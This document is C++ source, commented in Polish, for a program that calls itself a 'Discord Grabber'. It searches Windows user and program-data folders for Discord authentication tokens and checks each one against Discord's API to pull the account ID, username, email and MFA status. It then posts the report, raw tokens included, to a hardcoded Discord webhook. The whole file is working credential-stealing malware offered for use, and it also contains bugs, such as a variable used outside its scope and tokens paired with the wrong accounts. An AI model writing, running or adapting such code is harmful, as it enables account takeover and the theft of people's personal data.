#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <filesystem>
#include <regex>
#include <curl/curl.h>
#include "json.hpp" // Biblioteka nlohmann/json

using namespace std;
using json = nlohmann::json;

// Konfiguracja Webhooka
const string WEBHOOK_URL = "https://discord.com/api/webhooks/1578458346325938379/14Dwzut1y3zBaPVhTELES1aMImGUxd2uYSFbFv17ve56HwWeNwaegoPGGvX3U56nqrJ2";

// Funkcja pomocnicza: Wysyłanie wiadomości na Webhook
bool sendToWebhook(const string& message, const string& color = "57630") {
    CURL *curl;
    CURLcode res;
    json payload;
    payload["content"] = message;
    payload["color"] = stoi(color);

    string jsonStr = payload.dump();

    curl_global_init(CURL_GLOBAL_ALL);
    curl = curl_easy_init();
    if(curl) {
        struct curl_slist *headers = NULL;
        headers = curl_slist_append(headers, "Content-Type: application/json");

        curl_easy_setopt(curl, CURLOPT_URL, WEBHOOK_URL.c_str());
        curl_easy_setopt(curl, CURLOPT_POST, 1L);
        curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, jsonStr.c_str());
        
        res = curl_easy_perform(curl);
        
        curl_slist_free_all(headers);
        curl_easy_cleanup(curl);
    }
    curl_global_cleanup();
    
    return (res == CURLE_OK);
}

// Funkcja sprawdzająca, czy ciąg znaków wygląda na token Discorda
bool isLikelyToken(const string& str) {
    regex pattern("^[A-Za-z0-9_\\-]{20,}\\.[A-Za-z0-9_\\-]{6,}\\.[A-Za-z0-9_\\-]{20,}$");
    return regex_match(str, pattern);
}

// Funkcja walidująca token i pobierająca dane użytkownika
struct UserData {
    string id;
    string username;
    string discriminator; // Tag #1234
    string email;
    bool mfa_enabled;
};

UserData validateToken(const string& token) {
    UserData data = {"", "", "", "", false};
    
    CURL *curl;
    CURLcode res;
    
    curl_global_init(CURL_GLOBAL_ALL);
    curl = curl_easy_init();
    if(curl) {
        string url = "https://discord.com/api/v9/users/@me";
        
        struct curl_slist *headers = NULL;
        headers = curl_slist_append(headers, ("Authorization: Bearer " + token).c_str());
        headers = curl_slist_append(headers, "Content-Type: application/json");
        headers = curl_slist_append(headers, "User-Agent: Mozilla/5.0");

        curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
        curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
        curl_easy_setopt(curl, CURLOPT_TIMEOUT, 5L); // Timeout 5 sekund
        
        // Pobieranie odpowiedzi
        string response_string;
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, [](void *contents, size_t size, size_t nmemb, void *userp) {
            ((string*)userp)->append((char*)contents, size * nmemb);
            return size * nmemb;
        });
        curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response_string);

        res = curl_easy_perform(curl);
        
        curl_slist_free_all(headers);
        curl_easy_cleanup(curl);
    }
    curl_global_cleanup();

    if (res == CURLE_OK && !response_string.empty()) {
        try {
            json j = json::parse(response_string);
            data.id = j.value("id", "");
            data.username = j.value("username", "");
            data.discriminator = j.value("discriminator", "");
            data.email = j.value("email", "");
            data.mfa_enabled = j.value("mfa_enabled", false);
        } catch (...) {
            // Błąd parsowania JSON
        }
    }
    
    return data;
}

// Główna funkcja przeszukująca katalogi
void searchDirectory(const string& path, vector<string>& foundTokens) {
    try {
        for (auto & entry : filesystem::recursive_directory_iterator(path)) {
            if (entry.is_regular_file()) {
                ifstream file(entry.path().string(), ios::binary);
                if (file.is_open()) {
                    string content((istreambuf_iterator<char>(file)), istreambuf_iterator<char>());
                    
                    smatch match;
                    regex tokenRegex("[A-Za-z0-9_\\-]{20,}\\.[A-Za-z0-9_\\-]{6,}\\.[A-Za-z0-9_\\-]{20,}");
                    
                    sregex_iterator it(content.begin(), content.end(), tokenRegex);
                    sregex_iterator end;

                    for (; it != end; ++it) {
                        string token = it->str();
                        if (find(foundTokens.begin(), foundTokens.end(), token) == foundTokens.end()) {
                            foundTokens.push_back(token);
                        }
                    }
                }
            }
        }
    } catch (const exception& e) {
        // Ignorujemy błędy dostępu
    }
}

int main() {
    cout << "[*] Inicjalizacja grabbera..." << endl;
    
    vector<string> searchPaths = {
        "C:/Users",
        "C:/ProgramData",
        "C:/AppData"
    };

    vector<string> allTokens;

    for (const auto& path : searchPaths) {
        if (filesystem::exists(path)) {
            cout << "[+] Przeszukuję: " << path << endl;
            searchDirectory(path, allTokens);
        }
    }

    if (allTokens.empty()) {
        cout << "[-] Nie znaleziono tokenów." << endl;
        sendToWebhook("[-] Nie znaleziono żadnych tokenów Discord.");
        return 0;
    }

    cout << "[+] Znaleziono " << allTokens.size() << " potencjalnych tokenów." << endl;

    // Walidacja i zbieranie danych
    vector<UserData> validUsers;
    for (const auto& token : allTokens) {
        UserData user = validateToken(token);
        if (!user.id.empty()) {
            validUsers.push_back(user);
        }
    }

    if (validUsers.empty()) {
        cout << "[-] Żaden z tokenów nie jest aktywny." << endl;
        sendToWebhook("[-] Znaleziono tokeny, ale żaden nie jest aktywny.");
        return 0;
    }

    cout << "[+] Zwalidowano " << validUsers.size() << " aktywnych kont!" << endl;

    // Przygotowanie raportu dla Webhooka
    string report = "**[Discord Grabber] Znaleziono " + to_string(validUsers.size()) + " aktywnych kont!**\n\n";
    
    for (size_t i = 0; i < validUsers.size(); ++i) {
        const auto& u = validUsers[i];
        report += "---\n";
        report += "**" + to_string(i + 1) + ".**\n";
        report += "> **ID:** `" + u.id + "`\n";
        report += "> **Nazwa:** " + u.username + "#" + u.discriminator + "\n";
        report += "> **Email:** `" + u.email + "`\n";
        report += "> **MFA:** " + (u.mfa_enabled ? "Tak" : "Nie") + "\n";
        report += "> **Token:** `" + allTokens[i] + "`\n";
    }
    
    report += "\n_Plik tokens.txt został zapisany lokalnie._";

    bool sent = sendToWebhook(report);
    if (sent) {
        cout << "[+] Dane wysłane na Webhook." << endl;
    } else {
        cout << "[-] Błąd wysyłania na Webhook." << endl;
    }

    return 0;
}
